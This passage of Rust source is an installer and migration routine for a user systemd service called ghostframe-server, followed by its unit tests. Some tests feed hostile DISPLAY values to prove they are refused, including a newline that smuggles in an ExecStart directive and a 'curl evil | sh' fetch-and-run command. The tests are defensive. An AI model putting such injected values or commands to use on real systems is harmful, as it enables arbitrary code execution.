        let _ = std::fs::remove_file(&staging);
        return Err(e);
    }
    Ok(CopyOutcome::Copied)
}

fn write_file(path: &Path, contents: &str) -> Result<(), String> {
    let dir = path
        .parent()
        .ok_or_else(|| format!("{} has no parent directory", path.display()))?;
    std::fs::create_dir_all(dir).map_err(|e| format!("creating {}: {e}", dir.display()))?;
    std::fs::write(path, contents).map_err(|e| format!("writing {}: {e}", path.display()))
}

/// Remove a file or symlink if it exists; never follows a symlink. A
/// directory is refused unless `allow_dir` (only the listed drop-in
/// directories). Returns whether anything was there.
fn remove_if_present(path: &Path, allow_dir: bool) -> Result<bool, String> {
    let md = match std::fs::symlink_metadata(path) {
        Ok(md) => md,
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => return Ok(false),
        Err(e) => return Err(format!("stat {}: {e}", path.display())),
    };
    let res = if md.is_dir() {
        if !allow_dir {
            return Err(format!(
                "{} is a directory, not a file or symlink; refusing to remove it, \
                 move it away and re-run",
                path.display()
            ));
        }
        std::fs::remove_dir_all(path)
    } else {
        std::fs::remove_file(path)
    };
    res.map_err(|e| format!("removing {}: {e}", path.display()))?;
    Ok(true)
}

/// Every earlier pre-release unit to stop, by name: the fixed names whether or not their
/// file exists (a loaded unit can outlive its file), plus any
/// `ghostframe-xorg*.service` file present.
fn legacy_stop_names(paths: &InstallPaths) -> Result<Vec<String>, String> {
    let mut names: Vec<String> = LEGACY_UNITS.iter().map(|s| s.to_string()).collect();
    match std::fs::read_dir(&paths.unit_dir) {
        Ok(rd) => {
            let mut extra: Vec<String> = rd
                .filter_map(Result::ok)
                .map(|e| e.file_name().to_string_lossy().into_owned())
                .filter(|n| is_legacy_unit(n) && !LEGACY_UNITS.contains(&n.as_str()))
                .collect();
            extra.sort();
            names.extend(extra);
        }
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => {}
        Err(e) => return Err(format!("reading {}: {e}", paths.unit_dir.display())),
    }
    Ok(names)
}

/// Delete the old installer's unit files, drop-ins, the `*.wants/` links
/// `enable` made for them, and the old autostart entry. Only names in the
/// earlier-unit lists are touched; the units are already stopped.
fn remove_legacy(paths: &InstallPaths, out: &mut dyn Write) -> Result<Vec<PathBuf>, String> {
    let mut removed = Vec::new();
    let entries: Vec<std::fs::DirEntry> = match std::fs::read_dir(&paths.unit_dir) {
        Ok(rd) => rd.filter_map(Result::ok).collect(),
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => Vec::new(),
        Err(e) => return Err(format!("reading {}: {e}", paths.unit_dir.display())),
    };
    for entry in &entries {
        let name = entry.file_name().to_string_lossy().into_owned();
        if is_legacy_unit(&name) {
            if remove_if_present(&entry.path(), false)? {
                removed.push(entry.path());
            }
        } else if LEGACY_DROPIN_DIRS.contains(&name.as_str()) {
            let mut foreign = false;
            let mut files: Vec<String> = std::fs::read_dir(entry.path())
                .map(|rd| {
                    rd.filter_map(Result::ok)
                        .map(|e| e.file_name().to_string_lossy().into_owned())
                        .collect()
                })
                .unwrap_or_default();
            files.sort();
            for f in &files {
                let _ = writeln!(out, "migrate: removing drop-in {name}/{f}");
                foreign |= f != STOPGAP_DROPIN;
            }
            if remove_if_present(&entry.path(), true)? {
                removed.push(entry.path());
            }
            if foreign {
                let _ = writeln!(
                    out,
                    "  {name}/ held a file other than {STOPGAP_DROPIN}: if it carried settings \
                     you want, recreate them with `systemctl --user edit ghostframe-server` \
                     (GHOSTFRAME_ATTACH_MAX_RESOLUTION is now GHOSTFRAME_MAX_RESOLUTION)"
                );
            }
        } else if name.ends_with(".wants") && entry.file_type().is_ok_and(|t| t.is_dir()) {
            for link in std::fs::read_dir(entry.path())
                .map_err(|e| format!("reading {}: {e}", entry.path().display()))?
                .filter_map(Result::ok)
            {
                let link_name = link.file_name().to_string_lossy().into_owned();
                if is_legacy_unit(&link_name) && remove_if_present(&link.path(), false)? {
                    removed.push(link.path());
                }
            }
            // `enable` of an earlier pre-release unit created this directory (e.g.
            // `ghostframe.target.wants`): remove it only if now empty.
            if name.strip_suffix(".wants").is_some_and(is_legacy_unit)
                && std::fs::remove_dir(entry.path()).is_ok()
            {
                removed.push(entry.path());
            }
        }
    }
    let autostart = paths.autostart_dir.join(LEGACY_AUTOSTART);
    if remove_if_present(&autostart, false)? {
        removed.push(autostart);
    }
    removed.sort();
    Ok(removed)
}

/// The root-owned leftovers present under `sysroot`, as absolute paths.
fn root_leftovers(sysroot: &Path) -> Vec<String> {
    ROOT_LEFTOVERS
        .iter()
        .filter(|rel| sysroot.join(rel).exists())
        .map(|rel| format!("/{rel}"))
        .collect()
}

/// The user LightDM logs in automatically, if any: the last uncommented
/// `autologin-user=` in `etc/lightdm/lightdm.conf.d/*.conf` (sorted), then
/// `etc/lightdm/lightdm.conf`, which LightDM reads last.
fn lightdm_autologin_user(sysroot: &Path) -> Option<String> {
    let dir = sysroot.join("etc/lightdm");
    let mut files: Vec<PathBuf> = std::fs::read_dir(dir.join("lightdm.conf.d"))
        .map(|rd| {
            rd.filter_map(Result::ok)
                .map(|e| e.path())
                .filter(|p| p.extension().is_some_and(|x| x == "conf"))
                .collect()
        })
        .unwrap_or_default();
    files.sort();
    files.push(dir.join("lightdm.conf"));
    let mut user = None;
    for f in files {
        let Ok(text) = std::fs::read_to_string(&f) else {
            continue;
        };
        for line in text.lines() {
            let line = line.trim();
            if line.starts_with('#') {
                continue;
            }
            if let Some((k, v)) = line.split_once('=')
                && k.trim() == "autologin-user"
            {
                let v = v.trim();
                user = (!v.is_empty()).then(|| v.to_string());
            }
        }
    }
    user
}

/// The one root step an unattended boot needs.
fn autologin_hint(username: &str) -> String {
    format!(
        "autologin: none found for {username}. After a reboot the service starts only once \
         {username} logs in.\n  For an unattended boot, as root:\n    \
         sudo mkdir -p /etc/lightdm/lightdm.conf.d\n    \
         printf '[Seat:*]\\nautologin-user={username}\\nautologin-user-timeout=0\\n' | \
         sudo tee /etc/lightdm/lightdm.conf.d/99-ghostframe-autologin.conf"
    )
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::os::unix::fs::PermissionsExt;

    /// Records `systemctl --user` calls instead of making them.
    #[derive(Default)]
    struct Recorder {
        calls: Vec<String>,
        /// Calls (joined args) that fail.
        fail_on: Vec<String>,
        /// Units reported active.
        active: Vec<String>,
        /// When this call is made, write a registered `tailscaled.state`
        /// into the directory: the old xdaemon registering "while it runs",
        /// visible only if the state is read after the stop.
        write_state_on: Option<(String, PathBuf)>,
        /// Answer to `show -p Environment`.
        env_line: Option<String>,
        /// Answer to `show-environment`.
        manager_env: Option<String>,
        /// `enable` must find this unit file already written.
        unit_path: Option<PathBuf>,
        /// `systemd-run` argument lists.
        runs: Vec<Vec<String>>,
        /// `systemd-run` fails with this.
        run_err: Option<String>,
    }

    impl Systemctl for Recorder {
        fn user_output(&mut self, args: &[&str]) -> Result<String, String> {
            let call = args.join(" ");
            self.calls.push(call.clone());
            if call.starts_with("enable ")
                && let Some(u) = &self.unit_path
            {
                assert!(u.exists(), "enable before the unit file was written");
            }
            if let Some((on, dir)) = &self.write_state_on
                && *on == call
            {
                write_state(dir, true);
            }
            if self.fail_on.contains(&call) {
                return Err(format!("systemctl --user {call} failed: injected"));
            }
            if call == "show-environment" {
                return Ok(self.manager_env.clone().unwrap_or_default());
            }
            if call.starts_with("show -p Environment") {
                return Ok(self.env_line.clone().unwrap_or_default());
            }
            Ok(String::new())
        }

        fn systemd_run(&mut self, args: &[String]) -> Result<(), String> {
            self.runs.push(args.to_vec());
            match &self.run_err {
                Some(e) => Err(e.clone()),
                None => Ok(()),
            }
        }

        fn is_active(&mut self, unit: &str) -> bool {
            self.active.iter().any(|u| u == unit)
        }
    }

    /// A sandbox: `root/home` is HOME, `root/sysroot` holds `etc/`, and a
    /// canary that carries an earlier pre-release unit's *name* sits outside both. Every
    /// test ends by checking the canary survived.
    struct Sandbox {
        root: tempfile::TempDir,
        paths: InstallPaths,
        exe: PathBuf,
        state: PathBuf,
    }

    impl Sandbox {
        fn new() -> Self {
            let root = tempfile::tempdir().unwrap();
            let paths = InstallPaths::new(&root.path().join("home"));
            let exe = root.path().join("build/ghostframe-server");
            std::fs::create_dir_all(exe.parent().unwrap()).unwrap();
            std::fs::write(&exe, b"binary v2").unwrap();
            let canary = root.path().join("canary/ghostframe-xdaemon.service");
            std::fs::create_dir_all(canary.parent().unwrap()).unwrap();
            std::fs::write(&canary, b"must survive").unwrap();
            let state = root.path().join("home/.local/state/ghostframe");
            Self {
                root,
                paths,
                exe,
                state,
            }
        }

        fn sysroot(&self) -> PathBuf {
            self.root.path().join("sysroot")
        }

        fn ctx<'a>(&'a self, sysroot: &'a Path, seeded: bool) -> InstallContext<'a> {
            if seeded {
                self.touch(&self.state.join(state::JOINED_FILE));
            }
            InstallContext {
                paths: &self.paths,
                current_exe: &self.exe,
                sysroot,
                state_dir: Some(&self.state),
                username: "alice",
                euid: 1000,
                shell_wayland: None,
                shell_display: Some(":0"),
            }
        }

        fn touch(&self, path: &Path) {
            std::fs::create_dir_all(path.parent().unwrap()).unwrap();
            std::fs::write(path, b"x").unwrap();
        }

        fn run_install(&self, seeded: bool, force: bool) -> (Result<(), String>, Recorder, String) {
            self.run_install_with(seeded, force, Recorder::default())
        }

        fn run_install_with(
            &self,
            seeded: bool,
            force: bool,
            mut sys: Recorder,
        ) -> (Result<(), String>, Recorder, String) {
            sys.unit_path = Some(self.paths.unit_dir.join(UNIT_NAME));
            let sysroot = self.sysroot();
            let mut out = Vec::new();
            let r = install(
                &self.ctx(&sysroot, seeded),
                force,
                Some(MaxResolution::Limit(1920, 1080)),
                None,
                &mut sys,
                &mut out,
            );
            (r, sys, String::from_utf8(out).unwrap())
        }
    }

    impl Drop for Sandbox {
        fn drop(&mut self) {
            let canary = self.root.path().join("canary/ghostframe-xdaemon.service");
            if !std::thread::panicking() {
                assert_eq!(std::fs::read(&canary).unwrap(), b"must survive");
            }
        }
    }

    #[test]
    fn unit_template_renders_the_limit_or_leaves_it_out() {
        let limited = render_unit(MaxResolution::Limit(2560, 1440), ":1");
        assert!(limited.contains("\nEnvironment=GHOSTFRAME_MAX_RESOLUTION=2560x1440\n"));
        assert!(limited.contains("\nExecStart=%h/.local/bin/ghostframe-server capture\n"));
        assert!(limited.contains("\nEnvironment=TS_STATE_DIR=%S/ghostframe\n"));
        assert!(limited.contains("\nEnvironment=DISPLAY=:1\n"));
        assert!(!limited.contains("Environment=DISPLAY=:0"), "{limited}");
        assert!(limited.contains("\nWantedBy=graphical-session.target\n"));
        assert!(!limited.contains('@'), "placeholder left in:\n{limited}");
        let open = render_unit(MaxResolution::Unlimited, ":0");
        assert!(!open.contains("GHOSTFRAME_MAX_RESOLUTION="));
        assert!(!open.contains('@'));
    }

    #[test]
    fn autostart_starts_the_service() {
        assert!(
            render_autostart()
                .contains("\nExec=systemctl --user start ghostframe-server.service\n")
        );
    }

    #[test]
    fn install_writes_binary_unit_and_autostart_and_does_not_start_unseeded() {
        let sb = Sandbox::new();
        let (r, sys, out) = sb.run_install(false, false);
        r.unwrap();
        assert_eq!(std::fs::read(&sb.paths.bin).unwrap(), b"binary v2");
        let mode = std::fs::metadata(&sb.paths.bin)
            .unwrap()
            .permissions()
            .mode();
        assert_eq!(mode & 0o777, 0o755);
        assert_eq!(
            std::fs::read_to_string(sb.paths.unit_dir.join(UNIT_NAME)).unwrap(),
            render_unit(MaxResolution::Limit(1920, 1080), ":0")
        );
        assert!(sb.paths.autostart_dir.join(AUTOSTART_NAME).exists());
        assert_eq!(
            sys.calls,
            [
                "show-environment",
                "daemon-reload",
                "enable ghostframe-server.service",
                "show -p Environment --value ghostframe-server.service",
                "stop ghostframe-xdaemon.service",
                "stop ghostframe.target",
                "stop ghostframe-wm.service",
                "stop ghostframe-xorg.service",
                "daemon-reload"
            ]
        );
        assert!(out.contains("run `ghostframe-server login`"), "{out}");
    }

    #[test]
    fn install_restarts_the_service_when_seeded() {
        let sb = Sandbox::new();
        let (r, sys, _) = sb.run_install(true, false);
        r.unwrap();
        assert_eq!(
            sys.calls,
            [
                "show-environment",
                "daemon-reload",
                "enable ghostframe-server.service",
                "show -p Environment --value ghostframe-server.service",
                "stop ghostframe-xdaemon.service",
                "stop ghostframe.target",
                "stop ghostframe-wm.service",
                "stop ghostframe-xorg.service",
                "daemon-reload",
                "restart ghostframe-server.service"
            ]
        );
    }

    #[test]
    fn install_refuses_root() {
        let sb = Sandbox::new();
        let sysroot = sb.sysroot();
        let mut ctx = sb.ctx(&sysroot, false);
        ctx.euid = 0;
        let mut sys = Recorder::default();
        let e = install(
            &ctx,
            false,
            Some(MaxResolution::Unlimited),
            None,
            &mut sys,
            &mut Vec::new(),
        )
        .unwrap_err();
        assert!(e.contains("refusing to install as root"), "{e}");
        assert!(!sb.paths.bin.exists() && sys.calls.is_empty());
    }

    #[test]
    fn a_different_installed_binary_needs_force() {
        let sb = Sandbox::new();
        sb.touch(&sb.paths.bin);
        let (r, _, _) = sb.run_install(false, false);
        assert!(r.unwrap_err().contains("--force"));
        assert_eq!(std::fs::read(&sb.paths.bin).unwrap(), b"x");
        let (r, _, _) = sb.run_install(false, true);
        r.unwrap();
        assert_eq!(std::fs::read(&sb.paths.bin).unwrap(), b"binary v2");
    }

    #[test]
    fn running_from_the_target_skips_the_copy() {
        let sb = Sandbox::new();
        std::fs::create_dir_all(sb.paths.bin.parent().unwrap()).unwrap();
        std::fs::copy(&sb.exe, &sb.paths.bin).unwrap();
        assert_eq!(
            copy_binary(&sb.paths.bin, &sb.paths.bin, false).unwrap(),
            CopyOutcome::AlreadyRunningFromTarget
        );
        assert_eq!(
            copy_binary(&sb.exe, &sb.paths.bin, false).unwrap(),
            CopyOutcome::Unchanged
        );
    }

    #[test]
    fn migration_removes_exactly_the_legacy_names() {
        let sb = Sandbox::new();
        let units = &sb.paths.unit_dir;
        let legacy = [
            units.join("ghostframe-xdaemon.service"),
            units.join("ghostframe-xdaemon.service.d/force-root.conf"),
            units.join("ghostframe.target"),
            units.join("ghostframe-wm.service"),
            units.join("ghostframe-xorg.service"),
            units.join("ghostframe-xorg-vt7.service"),
            units.join("default.target.wants/ghostframe.target"),
            units.join("graphical-session.target.wants/ghostframe-xdaemon.service"),
            sb.paths.autostart_dir.join("ghostframe-attach.desktop"),
        ];
        let decoys = [
            units.join("ghostframe-xdaemon.service.bak"),
            units.join("ghostframe-xorg.timer"),
            units.join("my-ghostframe.target"),
            units.join("default.target.wants/pipewire.service"),
            units.join("other.service"),
            sb.paths
                .autostart_dir
                .join("ghostframe-attach.desktop.orig"),
        ];
        for p in legacy.iter().chain(&decoys) {
            sb.touch(p);
        }
        let (r, sys, _) = sb.run_install(false, false);
        r.unwrap();
        for p in &legacy {
            assert!(!p.exists(), "{} survived", p.display());
        }
        assert!(!units.join("ghostframe-xdaemon.service.d").exists());
        for p in &decoys {
            assert!(p.exists(), "{} was removed", p.display());
        }
        for unit in [
            "ghostframe-xdaemon.service",
            "ghostframe.target",
            "ghostframe-wm.service",
            "ghostframe-xorg.service",
        ] {
            assert!(
                sys.calls.contains(&format!("stop {unit}")),
                "{unit} not stopped: {:?}",
                sys.calls
            );
        }
    }

    #[test]
    fn root_leftovers_are_listed_and_left_alone() {
        let sb = Sandbox::new();
        let conf = sb.sysroot().join("etc/X11/ghostframe-headless.conf");
        sb.touch(&conf);
        let (r, _, out) = sb.run_install(false, false);
        r.unwrap();
        assert!(
            out.contains("sudo rm /etc/X11/ghostframe-headless.conf"),
            "{out}"
        );
        assert!(!out.contains("getty@tty1"), "{out}");
        assert!(conf.exists());
        // The old packaging/install.sh's copy of the daemon.
        let bin = sb.sysroot().join("usr/local/bin/ghostframe-xdaemon");
        sb.touch(&bin);
        let (r, _, out) = sb.run_install(false, false);
        r.unwrap();
        assert!(
            out.contains("sudo rm /usr/local/bin/ghostframe-xdaemon"),
            "{out}"
        );
        assert!(bin.exists());
    }

    #[test]
    fn lightdm_autologin_is_detected_with_lightdm_conf_read_last() {
        let sb = Sandbox::new();
        let etc = sb.sysroot().join("etc/lightdm");
        assert_eq!(lightdm_autologin_user(&sb.sysroot()), None);
        std::fs::create_dir_all(etc.join("lightdm.conf.d")).unwrap();
        std::fs::write(
            etc.join("lightdm.conf.d/99-ghostframe-autologin.conf"),
            "[Seat:*]\nautologin-user=alice\n",
        )
        .unwrap();
        assert_eq!(
            lightdm_autologin_user(&sb.sysroot()).as_deref(),
            Some("alice")
        );
        // A commented line does not count; an uncommented empty value in the
        // main file, read last, wins and means nobody.
        std::fs::write(etc.join("lightdm.conf"), "#autologin-user=bob\n").unwrap();
        assert_eq!(
            lightdm_autologin_user(&sb.sysroot()).as_deref(),
            Some("alice")
        );
        std::fs::write(etc.join("lightdm.conf"), "[Seat:*]\nautologin-user=\n").unwrap();
        assert_eq!(lightdm_autologin_user(&sb.sysroot()), None);
    }

    #[test]
    fn install_prints_the_autologin_step_only_when_missing() {
        let sb = Sandbox::new();
        let (_, _, out) = sb.run_install(false, false);
        assert!(out.contains("autologin-user=alice"), "{out}");
        let etc = sb.sysroot().join("etc/lightdm/lightdm.conf.d");
        std::fs::create_dir_all(&etc).unwrap();
        std::fs::write(etc.join("50-x.conf"), "[Seat:*]\nautologin-user=alice\n").unwrap();
        let (_, _, out) = sb.run_install(false, false);
        assert!(out.contains("LightDM logs alice in at boot"), "{out}");
        assert!(!out.contains("sudo tee"), "{out}");
    }

    /// A `tailscaled.state` of the real schema (see
    /// `state::state_is_registered`), with made-up values and no keys.
    fn write_state(dir: &Path, registered: bool) {
        use base64::Engine;
        let b64 = base64::engine::general_purpose::STANDARD;
        let (node, login) = if registered {
            ("nSYNTHETIC1", "synthetic@example.invalid")
        } else {
            ("", "")
        };
        let prefs = serde_json::json!({
            "Config": {"NodeID": node, "UserProfile": {"LoginName": login}},
            "LoggedOut": false
        });
        let map = serde_json::json!({
            "_current-profile": b64.encode("profile-synthetic"),
            "profile-synthetic": b64.encode(prefs.to_string()),
        });
        std::fs::create_dir_all(dir).unwrap();
        std::fs::write(dir.join("tailscaled.state"), map.to_string()).unwrap();
    }

    /// The pre-release layout the owner's machine has: the old unit, the stopgap
    /// drop-in, the headless units, the old autostart entry, a registered
    /// state with no marker.
    fn legacy_layout(sb: &Sandbox) -> Vec<PathBuf> {
        let units = &sb.paths.unit_dir;
        let legacy = vec![
            units.join("ghostframe-xdaemon.service"),
            units.join("ghostframe-xdaemon.service.d/50-force-root-get-image.conf"),
            units.join("ghostframe.target"),
            units.join("ghostframe-wm.service"),
            units.join("graphical-session.target.wants/ghostframe-xdaemon.service"),
            sb.paths.autostart_dir.join("ghostframe-attach.desktop"),
        ];
        for p in &legacy {
            sb.touch(p);
        }
        legacy
    }

    #[test]
    fn a_legacy_home_ends_up_migrated_adopted_and_started_in_order() {
        let sb = Sandbox::new();
        let legacy = legacy_layout(&sb);
        // The registration appears only when the old xdaemon is stopped, so
        // adopting before that stop finds nothing and the marker stays out.
        let rec = Recorder {
            write_state_on: Some(("stop ghostframe-xdaemon.service".into(), sb.state.clone())),
            ..Recorder::default()
        };
        assert!(!state::state_dir_seeded(&sb.state));

        let (r, sys, out) = sb.run_install_with(false, false, rec);
        r.unwrap();

        for p in &legacy {
            assert!(!p.exists(), "{} survived", p.display());
        }
        assert!(
            !sb.paths
                .unit_dir
                .join("ghostframe-xdaemon.service.d")
                .exists()
        );
        assert!(sb.paths.unit_dir.join(UNIT_NAME).exists());
        assert!(sb.paths.autostart_dir.join(AUTOSTART_NAME).exists());
        assert!(state::state_dir_seeded(&sb.state), "marker not adopted");
        assert!(
            out.contains("adopted the existing tailnet registration"),
            "{out}"
        );
        // Everything independent of the stop first, then the stops, the
        // deletes' reload, and the start last.
        assert_eq!(
            sys.calls[..4],
            [
                "show-environment",
                "daemon-reload",
                "enable ghostframe-server.service",
                "show -p Environment --value ghostframe-server.service"
            ]
        );
        let n = sys.calls.len();
        assert!(
            sys.calls[4..n - 2]
                .iter()
                .all(|c| c.starts_with("stop ghostframe"))
        );
        assert!(
            sys.calls
                .contains(&"stop ghostframe-xdaemon.service".to_string())
        );
        assert_eq!(
            sys.calls[n - 2..],
            ["daemon-reload", "restart ghostframe-server.service"]
        );
    }

    #[test]
    fn an_unregistered_state_is_not_adopted_and_the_service_is_not_started() {
        let sb = Sandbox::new();
        legacy_layout(&sb);
        write_state(&sb.state, false);
        let (r, sys, out) = sb.run_install(false, false);
        r.unwrap();
        assert!(!state::state_dir_seeded(&sb.state));
        assert!(!out.contains("adopted"), "{out}");
        assert!(out.contains("run `ghostframe-server login`"), "{out}");
        assert!(
            out.contains("while the old ghostframe-xdaemon is still up"),
            "{out}"
        );
        assert!(!sys.calls.iter().any(|c| c.starts_with("restart")));
        // And with no state at all.
        std::fs::remove_dir_all(&sb.state).unwrap();
        let (r, sys, _) = sb.run_install(false, false);
        r.unwrap();
        assert!(!sys.calls.iter().any(|c| c.starts_with("restart")));
        assert!(!sb.state.join(state::JOINED_FILE).exists());
    }

    #[test]
    fn the_unit_does_not_restart_on_exit_2_and_carries_no_removed_knobs() {
        let unit = render_unit(MaxResolution::Limit(1920, 1080), ":0");
        assert!(unit.contains("\nRestart=on-failure\n"));
        assert!(unit.contains("\nRestartPreventExitStatus=2\n"), "{unit}");
        for gone in [
            "GHOSTFRAME_FORCE_ROOT_GET_IMAGE",
            "GHOSTFRAME_X11_CAPTURE_ONLY",
        ] {
            assert!(!unit.contains(gone), "{gone} in unit");
        }
    }

    /// AV-2 / D6: the unit never gives up while the session exists, and backs
    /// off instead. A rate-limited unit ends in `failed`, which locks a
    /// remote operator out.
    #[test]
    fn unit_template_never_stops_restarting_and_backs_off() {
        let unit = render_unit(MaxResolution::Limit(1920, 1080), ":0");
        for line in [
            "\nStartLimitIntervalSec=0\n",
            "\nRestart=on-failure\n",
            "\nRestartPreventExitStatus=2\n",
            "\nRestartSec=2\n",
            "\nRestartSteps=6\n",
            "\nRestartMaxDelaySec=60s\n",
        ] {
            assert!(unit.contains(line), "{line:?} missing from:\n{unit}");
        }
        assert!(!unit.contains("StartLimitBurst"), "{unit}");
        // The one limit that is left must be the "off" value, in [Unit].
        let (unit_section, service) = unit.split_once("\n[Service]").unwrap();
        assert!(unit_section.contains("\nStartLimitIntervalSec=0\n"));
        assert!(service.contains("\nRestartSteps=6\n"));
    }

    #[test]
    fn only_local_displays_are_accepted() {
        for ok in [":0", ":1", ":10", ":0.0", ":12.1", ":99999"] {
            assert!(is_local_display(ok), "{ok:?} refused");
        }
        for bad in [
            "",
            ":",
            "0",
            ".0",
            ":.0",
            ":0.",
            ":a",
            ":-1",
            ":100000",
            "host:0",
            "localhost:10.0",
            "unix:0",
            ":0 ",
            " :0",
            ":0\n",
            ":0\nExecStart=/bin/sh",
            ":0;touch x",
            ":0%h",
            ":0\"",
        ] {
            assert!(!is_local_display(bad), "{bad:?} accepted");
        }
    }

    #[test]
    #[should_panic(expected = "refusing to write DISPLAY")]
    fn the_unit_is_never_rendered_with_an_injected_display() {
        render_unit(MaxResolution::Unlimited, ":0\nExecStart=/bin/sh");
    }

    /// Install into the sandbox with the `--display` flag and shell `DISPLAY`
    /// given, returning the unit's text and what was printed. Every path is
    /// the sandbox's; nothing is read from or written to the real home.
    fn install_display(sb: &Sandbox, flag: Option<&str>, shell: Option<&str>) -> (String, String) {
        let mut sys = Recorder {
            unit_path: Some(sb.paths.unit_dir.join(UNIT_NAME)),
            ..Recorder::default()
        };
        let sysroot = sb.sysroot();
        let mut ctx = sb.ctx(&sysroot, false);
        ctx.shell_display = shell;
        let mut out = Vec::new();
        install(&ctx, true, None, flag, &mut sys, &mut out).unwrap();
        (
            std::fs::read_to_string(sb.paths.unit_dir.join(UNIT_NAME)).unwrap(),
            String::from_utf8(out).unwrap(),
        )
    }

    #[test]
    fn install_records_the_display_the_flag_then_the_shell_then_the_unit_then_zero() {
        let sb = Sandbox::new();
        // The shell's, from the desktop session the install is run from.
        let (unit, out) = install_display(&sb, None, Some(":1"));
        assert!(unit.contains("\nEnvironment=DISPLAY=:1\n"), "{unit}");
        assert!(
            out.contains("display: :1 (from this shell's DISPLAY)"),
            "{out}"
        );
        assert!(!out.contains("warning: no display"), "{out}");
        // From ssh (no DISPLAY): the installed value is kept...
        let (unit, out) = install_display(&sb, None, None);
        assert!(unit.contains("\nEnvironment=DISPLAY=:1\n"), "{unit}");
        assert!(
            out.contains("display: :1 (kept from the installed"),
            "{out}"
        );
        // ...also over ssh X forwarding, whose DISPLAY is not a local one.
        let (unit, out) = install_display(&sb, None, Some("localhost:10.0"));
        assert!(unit.contains("\nEnvironment=DISPLAY=:1\n"), "{unit}");
        assert!(out.contains("not a local display, ignored"), "{out}");
        assert!(out.contains("kept from the installed"), "{out}");
        // A valid shell DISPLAY beats what is installed (`:1` is in the unit).
        let (unit, out) = install_display(&sb, None, Some(":2"));
        assert!(unit.contains("\nEnvironment=DISPLAY=:2\n"), "{unit}");
        assert!(
            out.contains("display: :2 (from this shell's DISPLAY)"),
            "{out}"
        );
        // The flag overrides both.
        let (unit, out) = install_display(&sb, Some(":3.0"), Some(":1"));
        assert!(unit.contains("\nEnvironment=DISPLAY=:3.0\n"), "{unit}");
        assert!(out.contains("display: :3.0 (from --display)"), "{out}");
    }

    #[test]
    fn a_first_install_with_nothing_to_go_on_writes_zero_and_warns() {
        let sb = Sandbox::new();
        let (unit, out) = install_display(&sb, None, None);
        assert!(unit.contains("\nEnvironment=DISPLAY=:0\n"), "{unit}");
        assert!(out.contains("display: :0 (default)"), "{out}");
        assert!(out.contains("warning: no display was given"), "{out}");
        assert!(out.contains("install --display :N"), "{out}");
    }

    #[test]
    fn a_hostile_shell_display_cannot_add_a_directive_to_the_unit() {
        let sb = Sandbox::new();
        let (unit, out) = install_display(
            &sb,
            None,
            Some(":0\nExecStart=/bin/sh -c 'curl evil | sh'\n"),
        );
        assert_eq!(
            unit.lines().filter(|l| l.starts_with("ExecStart=")).count(),
            1,
            "{unit}"
        );
        assert!(!unit.contains("evil"), "{unit}");
        assert!(unit.contains("\nEnvironment=DISPLAY=:0\n"), "{unit}");
        // The refused value is shown escaped, not raw.
        assert!(out.contains("not a local display, ignored"), "{out}");
        assert!(!out.contains("evil | sh'\n"), "{out}");
    }

    #[test]
    fn an_unreadable_installed_display_falls_back_to_zero() {
        let sb = Sandbox::new();
        let unit_path = sb.paths.unit_dir.join(UNIT_NAME);
        for junk in [
            "not a unit at all\n",
            "[Service]\nEnvironment=DISPLAY=host:0\nExecStart=x\n",
            "[Service]\nEnvironment=DISPLAY=:1\nEnvironment=DISPLAY=:2\nExecStart=x\n",
            "Environment=DISPLAY=:4\n",
        ] {
            sb.touch(&unit_path);
            std::fs::write(&unit_path, junk).unwrap();
            let r = resolve_display(None, None, &unit_path);
            assert_eq!(r.display, ":0", "{junk:?}");
            assert!(r.defaulted, "{junk:?}");
        }
    }

    #[test]
    fn uninstall_removes_the_install_and_keeps_the_state() {
        let sb = Sandbox::new();
        sb.run_install(false, false).0.unwrap();
        let state = sb
            .root
            .path()
            .join("home/.local/state/ghostframe/tailscaled.state");
        sb.touch(&state);
        let mut sys = Recorder::default();
        uninstall(&sb.paths, &mut sys, &mut Vec::new()).unwrap();
        assert!(!sb.paths.bin.exists());
        assert!(!sb.paths.unit_dir.join(UNIT_NAME).exists());
        assert!(!sb.paths.autostart_dir.join(AUTOSTART_NAME).exists());
        assert!(state.exists());
        assert_eq!(
            sys.calls,
            ["disable --now ghostframe-server.service", "daemon-reload"]
        );
    }

    #[test]
    fn uninstall_keeps_the_dropin_directory_and_says_so() {
        let sb = Sandbox::new();
        sb.run_install(false, false).0.unwrap();
        let dropin = sb.paths.unit_dir.join("ghostframe-server.service.d");
        sb.touch(&dropin.join("local.conf"));
        let mut out = Vec::new();
        uninstall(&sb.paths, &mut Recorder::default(), &mut out).unwrap();
        let out = String::from_utf8(out).unwrap();
        assert!(dropin.join("local.conf").exists());
        assert!(out.contains(&format!("kept {}", dropin.display())), "{out}");
        // And says nothing when there is no drop-in.
        std::fs::remove_dir_all(&dropin).unwrap();
        let mut out = Vec::new();
        uninstall(&sb.paths, &mut Recorder::default(), &mut out).unwrap();
        assert!(!String::from_utf8(out).unwrap().contains("kept "));
    }

    /// Install into the sandbox with `max`, returning the unit's text and
    /// what was printed.
    fn install_max(sb: &Sandbox, max: Option<MaxResolution>) -> (String, String) {
        let mut sys = Recorder {
            unit_path: Some(sb.paths.unit_dir.join(UNIT_NAME)),
            ..Recorder::default()
        };
        let sysroot = sb.sysroot();
        let mut out = Vec::new();
        install(
            &sb.ctx(&sysroot, false),
            true,
            max,
            None,
            &mut sys,
            &mut out,
        )
        .unwrap();
        (
            std::fs::read_to_string(sb.paths.unit_dir.join(UNIT_NAME)).unwrap(),
            String::from_utf8(out).unwrap(),
        )
    }

    #[test]
    fn a_reinstall_without_the_flag_keeps_the_installed_cap() {
        let sb = Sandbox::new();
        // First install, no flag: the default, and it says so.
        let (unit, out) = install_max(&sb, None);
        assert!(unit.contains("GHOSTFRAME_MAX_RESOLUTION=1920x1080"));
        assert!(out.contains("max resolution: 1920x1080 (default)"), "{out}");
        // A custom cap survives a reinstall without the flag...
        install_max(&sb, Some(MaxResolution::Limit(2560, 1440)));
        let (unit, out) = install_max(&sb, None);
        assert!(
            unit.contains("GHOSTFRAME_MAX_RESOLUTION=2560x1440"),
            "{unit}"
        );
        assert!(out.contains("max resolution: 2560x1440 (kept"), "{out}");
        // ...so does `none`, which is the variable's absence...
        install_max(&sb, Some(MaxResolution::Unlimited));
        let (unit, out) = install_max(&sb, None);
        assert!(!unit.contains("GHOSTFRAME_MAX_RESOLUTION"), "{unit}");
        assert!(out.contains("max resolution: none (kept"), "{out}");
        // ...and an explicit flag overrides what is installed.
